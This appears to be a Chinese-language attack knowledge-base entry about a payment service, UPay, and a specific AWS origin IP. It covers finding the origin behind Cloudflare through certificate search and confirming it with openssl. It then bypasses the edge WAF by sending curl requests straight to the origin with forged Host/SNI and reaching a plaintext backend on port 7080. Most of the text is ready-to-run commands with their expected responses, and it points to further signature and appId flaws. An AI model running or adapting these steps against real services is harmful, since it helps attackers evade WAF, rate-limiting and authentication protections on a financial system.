# UPay 源站 IP 直连：Cloudflare Origin CA 证书确认归属 + 未启用 Authenticated Origin Pulls + 7080 明文旁路

## 一、源站定位（FOFA 证书反查）
```bash
# 1) 用证书主体搜 FOFA / crt.sh / PDNS 找非 CDN 的 A 记录
#    FOFA: cert="upay.ink"   → 命中 13.215.180.202（AWS 新加坡段）
# 2) 校验该 IP 的证书是不是 Cloudflare 回源证书（O=CloudFlare Origin CA）
openssl s_client -connect 13.215.180.202:443 -servername api-test.upay.ink </dev/null 2>/dev/null \
  | openssl x509 -noout -subject -issuer
#   subject=... O = CloudFlare Origin CA     ← 证明这是 CF 回源，不是另一个 CDN 边缘
```

## 二、未启用 Authenticated Origin Pulls（mTLS）——非 CF 客户端可完整握手
```bash
curl -sk --noproxy '*' --resolve api-test.upay.ink:443:13.215.180.202 \
  "https://api-test.upay.ink/v1/api/open/systemconfig/list" \
  -D - -o body.json -w '\n[%{http_code} %{size_download}]\n'
#   命中：200 + 真实业务 JSON（x-result-code: 1），说明 CF 没有强制客户端证书
# 对照：/zzqq-root-nonexistent → 404/18B（gin 默认 404，md5 固定 53af239e...）
# 两条同时成立 ⇒ 打的就是源站，且不是边缘缓存/错误页伪装
curl -sk --noproxy '*' --resolve api-test.upay.ink:443:13.215.180.202 \
  "https://api-test.upay.ink/health" -o /dev/null -w '[health] %{http_code} %{size_download}\n'
#   命中：200 / 0B
```

## 三、7080/TCP 明文 HTTP 同后端
```bash
curl -s --noproxy '*' "http://13.215.180.202:7080/v1/api/open/order/queryall" \
  -H 'Content-Type: application/json' -d '{}' -w '\n[%{http_code} %{size_download}]\n'
#   命中：{"code":"10009","message":"Invalid signature"} ⇒ 同一 Go 后端、同路由族，明文无 TLS
```

## 四、边缘 WAF 绕过验证（同一 payload 两态）
```bash
P='{"appId":"zzzzzzzz","sign":"0"}'
# 边缘（走 CF）
curl -sS --noproxy '*' -o e.out -w '[edge] %{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' -d "$P" https://api-test.upay.ink/v1/api/open/order/queryall
#   → 403 / 919B（CF/WAF 拦截页）
# 源站直连
curl -sS -k --noproxy '*' --resolve api-test.upay.ink:443:13.215.180.202 -o o.out \
  -w '[origin] %{http_code} %{size_download}\n' \
  -H 'Content-Type: application/json' -d "$P" https://api-test.upay.ink/v1/api/open/order/queryall
#   → 200 / 111B {"code":"20014",...}  ⇒ 边缘规则在源站侧不存在
```

## 五、nginx catch-all
- 任意 Host 打到该 IP 均返回同一后端响应（无 vhost 隔离），说明运维只按 IP 暴露、靠 CF 做虚拟托管。

## 六、判定标准
1. 该 IP 证书 issuer/subject 为 CloudFlare Origin CA（归属确证）；
2. 非 CF 客户端（无 mTLS 客户端证书）能完成 TLS 并拿到业务 JSON（未开 Authenticated Origin Pulls）；
3. 同一 payload 在边缘 403、在源站 200（WAF 只在边缘）；
4. 另有一路明文端口（7080）可达同后端。

## 七、影响
- 全部边缘 WAF/限速/鉴权前置规则可被绕过，直打业务后端；
- 明文 7080 便于中间人观察/篡改（同网段或路径上）；
- 不直接等于接管：仍需业务层漏洞（见 kb#29087 appId oracle、kb#29133 order/create 零验签）。

## 八、常见坑
- 只看 `--resolve` 得到 200 就以为打到了源站 —— 必须用 404 md5 基线与 /health 双点确认；
- 证书 subject 里 `O=CloudFlare Origin CA` 是回源证书，不要误判成"这是 Cloudflare 边缘"；
- 走平台 mitm 代理会把 Host/SNI 改写，导致全阴性 → 一律 `--noproxy '*'`。